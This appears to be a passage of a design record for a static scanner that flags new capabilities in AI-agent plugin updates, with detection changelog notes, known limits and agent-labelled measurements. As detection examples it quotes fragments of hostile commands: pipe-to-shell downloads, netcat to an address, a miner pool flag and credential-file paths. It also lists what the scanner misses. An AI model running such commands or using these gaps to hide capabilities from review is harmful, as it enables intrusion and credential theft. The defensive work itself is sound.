- The message rule hid real runs: a heredoc written into a shell that
  `IO.popen("sh", "w")`, `PTY.spawn`, or `Open3.popen3` opened
  (`{ |io| io.puts <<~SH }`), or one passed to `system` after a message
  word used as a key (`system($cfg{warn} ? "true" : "sh", "-c", <<EOF)`),
  was text, a loss against every build since the twelfth review's. The
  rule is removed: a heredoc after a call runs again even when a message
  call takes it, which is the older false critical it was meant to fix,
  now a known limit.
- The lookbehind that lets a symbol name a call was tried at every
  position and backtracked over whitespace, so a file of long blank runs
  before a colon took 17 to 19 times as long as before (about 15 seconds
  for a 3.5 MB file, against under one). The call word is now matched first and the lookbehind only
  read after it; such a file takes what it did at the thirteenth review.
- A `$` after an eval counted as a Perl variable, so shell's
  `eval $(opam env)` in printed install text was critical; a `q{…}` or
  `%q(…)` literal counted whatever it held (`eval q{use JSON::PP; 1}`),
  as did a constant string before `//` or a redirection
  (`eval "$(pyenv init -)" 2>/dev/null`) and a word that ends a sentence
  (`eval them.`). These are quiet again.
- Any Perl subscript made a `#` line be read, so a comment naming
  `$ENV{HOME}`, `$self->{bin}`, or `$ARGV[0]` beside an install hint was
  critical or read a host. A subscript now counts only when it holds more
  than a name, number, or variable. In the other direction, `@{ Foo->…}`
  and `@{ ok ? … }` had been taken for shell expansions and skipped, a
  loss against the fourteenth review's build, as was `$#{…}`; both are
  read again, and so are package-qualified subscripts
  (`$main::h{ … }`), which only the eleventh review's build read.
- `Kernel.public_method(:system).call(<<~SH)` and
  `Kernel.send(*[:system, <<~SH])` name the call and run again.

Over the 3,667 corpus artifacts the only change is still the one malware
sample. A rule-and-host fuzz of Ruby and Perl files with line shapes from
the last four reviews, with the lines meant to be quiet left out and each
language given only its own interpolation forms, finds no lost critical
or host against the fifteenth, fourteenth, thirteenth, or eleventh
review's build. Hostile inputs of 1 and 4 MB, both reviews' slow shapes
included, take time linear in their size; the slowest shape against the
thirteenth review's build is Perl subscripts in comments, at about 3
times a small cost (0.15 seconds for 3.3 MB), and every other shape is
within about 1.4 times.

Known limits that remain:

- Subjects name files, so a rename reads as one entry removed and another
  added. The replay saw this (one plugin moved its files).
- Line-rule matches inside search patterns or regular-expression lists keep
  their findings, so they also add hosts and variables. Excluding them would
  change detection, which this ADR does not do.
- A count only rises when a new finding appears. A payload added to a code
  unit that already reports the same signal (the same script, say) adds no
  finding, so its count stays; the hosts written on every code line of a
  unit with a host-contacting signal are listed, so a new host still shows.
- The harness fetches only over HTTPS and writes snapshots from raw blobs
  (no checkout, archive, attributes, or filter drivers); a plugin whose
  source is not a plain HTTPS git remote is not replayed.
- Finding messages still remove C0 controls and escape sequences; file
  paths and manifest text mark them.
- A tool grant in a flow list spread over several lines (one official
  plugin command writes `allowed-tools` this way) is reported as not read
  rather than read; reading it needs the YAML subset reader to follow
  multi-line flow collections.
- A hook matcher that is an enumerated alternation of every letter, and
  environment variables in a server's configuration (`NODE_OPTIONS`,
  `LD_PRELOAD`), are not read.
- An address-shaped number with no version marker before it (`build
  10.0.1.5`, an OID, a four-part version after a flag such as
  `./install -v 1.2.3.4`) is read as an address, and so is one after `@`,
  also in a package manager's command (`npm i pkg@1.0.0.0` is not a valid
  npm version). A flag cannot tell a version (`-v 1.2.3.4`) from a verbose
  host (`nc -v 45.9.148.21`), so it is read as the host.
- The other way round, an address after a version marker the author
  chose (`APP_VERSION=`, `VER=`, `v=`, `--version`, `<version>`) is read
  as a version and left out, so a host can be named to look like one.
  Reading those as hosts would list every four-part version in a build
  script.
- A pool written with no scheme is read only after a miner's `-o` or
  `--url` or a config's `"url":` or `'url':`, and only with a port:
  `-o pool.evil.org` cannot be told from an output file. A known pool
  domain is read with or without a port.
- In Ruby and Perl, `system "…"` on the download's own line counts even
  in prose (`puts "your operating system 'x' needs: curl … | sh"`). On a
  nearby line, a call counts even when it runs something else
  (`system "echo", HELP` after a heredoc), and so does one in a heredoc's
  text, POD, a `=begin` block, or data after `__END__`, or after a
  trailing `#` comment, and so does an eval of code (shell text that
  evaluates a variable, `eval "$INIT"`, included), and a `#` line that
  holds interpolation is read even where it is a comment: a printed
  install hint next to such text is critical. A call inside a string or
  on a whole-line comment with no interpolation does not count, nor does
  `system cmd` with no string or parentheses, nor a call inside
  interpolation in a string (`msg = "#{system "sh", "-c", cmd}"`), nor a
  string that holds a call and is evaluated more than two lines before or
  three after the download; the word `system` before a string in a file
  of another language is never a call. An eval counts on a constant
  string when anything is joined to it or any code follows on its line
  (`eval "use X; 1" or die "… $0"`). A `<<NAME` outside a string is
  read as a heredoc even when it is a shift or sits in a comment, which
  only matters when a call word stands before it on its line: its body,
  up to the next line `NAME` or to the end of the file, is then read as
  run. So a string over several lines that holds `system "… <<SQL` with no
  line `SQL` after it runs the rest of the file, and a heredoc that a
  message call takes after a call on its line (`system(x) or die <<EOF`,
  `"#{system(x) ? "ok" : <<~MSG}"`) is read as run, so an install hint in
  the message is critical. Ruby poetry mode with two words after an eval
  (`eval decode blob`) reads as prose, and a `%q(…)` literal with another
  joined to it (`eval %q(sys) + %q(tem cmd)`) as a constant. A Ruby
  character literal that holds a quote (`?'`) is
  read as opening a string, which hides an opener after it on its line,
  and a heredoc passed to another runner (`Open3.pipeline`) is not run.
- A camelCase name that ends in `Version` (`appVersion = "1.2.3.4"`) is
  not read as a version marker, so its value is listed as an address.
- A four-part version after `>` (`pkg>1.0.0.0`, which reads like a tag), a
  container tag (`app:1.2.3.4`), or a Maven coordinate is listed as an
  address.
- A URL inside a download's own quoted text is part of that text, even
  when the string is a call's argument (`fetch('https://… curl x | sh')`):
  the call is kept, with its host `unknown`.
- Addresses and hosts written in prose that a network-call line holds (one
  official plugin's security guidance names `127.0.0.1`) are listed.
- The manifest lists only what a finding reports. Package installs
  (`pip install`, `brew install`, `docker run`), reads of credential files
  (`~/.aws/credentials`, `~/.netrc`, keychains), plain `sudo`, and
  instructions written in markdown prose have no rule, so they add no
  entry; see "Development measurements" below.
- Every tool grant is a `shell` entry, and a grant whose tool list gains a
  name widens, also when MCP tool names are only renamed or a grant
  narrows from `Bash` to a scoped `Bash(script:*)`. Any `hooks/*.json`
  file is read as hooks, Codex and Cursor hook files included.
- Lock validation checks form, not facts: evidence is not cross-checked
  against the locked findings, so a hand-edited lock with a recomputed
  digest can carry evidence that no finding supports.

## Development measurements

Development evidence under ADR-0001, measured on 5c01276 on 2026-12-06.
These are not public claims. The labels come from independent agents, not
from human reviewers, so they are a first read on how well the manifest
works, not ground truth.

### Replay of real updates (`scripts/capability-replay.mjs`)

The whole history of the official marketplace (4,231 manifest commits) gave
120 plugin updates. 117 were scanned. Two failed because the plugin has no
`.claude-plugin/plugin.json`, and one because its commit could no longer be
fetched. 37 of the 117 (31.6%) add or widen a capability by the report, and
every manifest was identical across two paths and two runs.

Two agents labeled each of the 316 entries reported as added or widened,
working separately. They agreed on 93.0% of entries (Cohen's kappa 0.91).
The 22 disagreements were settled by the written rule: what the old version
already had anywhere counts as moved, and fixture code counts as test-only.

| Label | Entries |
|---|---|
| a real new capability (2 with a wrong detail) | 19 |
| new opaque code (binaries, minified bundles) | 25 |
| new, but only in tests, fixtures, or dev tooling | 9 |
| moved or renamed (the subject names a file) | 114 |
| an inert asset (images, fonts, long-line documents) | 86 |
| not a capability | 63 |

Of the 97 entries other than opaque content, 19 (19.6%) are a real new
capability. Only 10 of the 37 flagged updates add one, opaque code
included. Most of the noise comes from these sources:
- files that moved, such as one plugin that merged its skills into one
  folder (93 identical `.br` files);
- tool grants without Bash and MCP tool renames, read as `shell` entries;
- Codex and Cursor hook files, read as hooks;
- strings in tests and fixtures.

For misses, two more agents read 25 sampled updates without seeing the
report, and listed what each update adds. They agree that 9 updates add
something and 14 add nothing. The report flags 7 of the 9, and 1 of the 14
(MCP server keys that were only renamed). Only about a third of the
additions they listed have a matching entry of the same kind (8 of 27, and
8 of 23). Most of the misses are instructions in skill markdown: `npx` or
`brew install` steps, hosts the agent is told to use, and tokens it is
told to read.

### Edits to clean artifacts (`scripts/capability-edit-bench.mjs`)

An agent that did not read Casefile's code or documentation wrote 218
edits. It wrote down what a reviewer would expect `verify` to report for
each one. Each edit was applied to 5 of 76 clean Anthropic plugins and
skills, and the edited copy was verified against a lock of the original. A
fixed hash of the edit ids holds 30% of the edits back for one final run;
those are not yet run. The development part has these results:

- Capability edits (111 edits, 555 applications): the right kind was
  reported for 53.7%. The exact target (host, variable, or file) was also
  named for 36.9%; a host written as `unknown`, or a path class, counts
  only toward the first number. Nothing was reported for 45.6%.
- By kind, the share reported with the right kind:

  | Kind | Share |
  |---|---|
  | `hook`, `server`, `opaque-content` | 100% |
  | `behavior` | 80% |
  | `network` | 59% |
  | `persistence` | 58% |
  | `write-outside` | 51% |
  | `shell` | 40% |
  | `privilege` | 33% |
  | `runtime-fetch` | 20% |
  | `secret-read` | 0% |

- Neutral edits (31 edits, 149 applications), such as reformatting,
  comments, prose, renames, and moving a file: none reported a capability
  change.
- Every edit gave the same result on all five bases. Results depend on how
  the change is written, not on where it lands.

The misses have the same cause as in the replay. The manifest is derived
from findings, and no rule reports a package install, a read of a
credential file, a plain `sudo`, `chmod`, or `useradd`, a network call in
Ruby, Go, or `axios`, or an instruction in markdown prose.

## Consequences

- Re-review focuses on what an update can now do, using the questions
  marketplace reviewers already ask, answered from reproducible static
  evidence.
- The manifest inherits every gap in static extraction. Hosts built at
  runtime, obfuscated code, and unsupported languages can hide a capability.
  Calling them "observed" and keeping `opaque-content` and
  incomplete-analysis entries visible is required. Without that, readers will
  treat the manifest as a complete permission list.
- The report and lock schemas grow, and each new detection surface has to
  decide whether it adds a manifest kind.
- Byte-level verification stays the gate, so existing locks and CI keep
  their meaning.
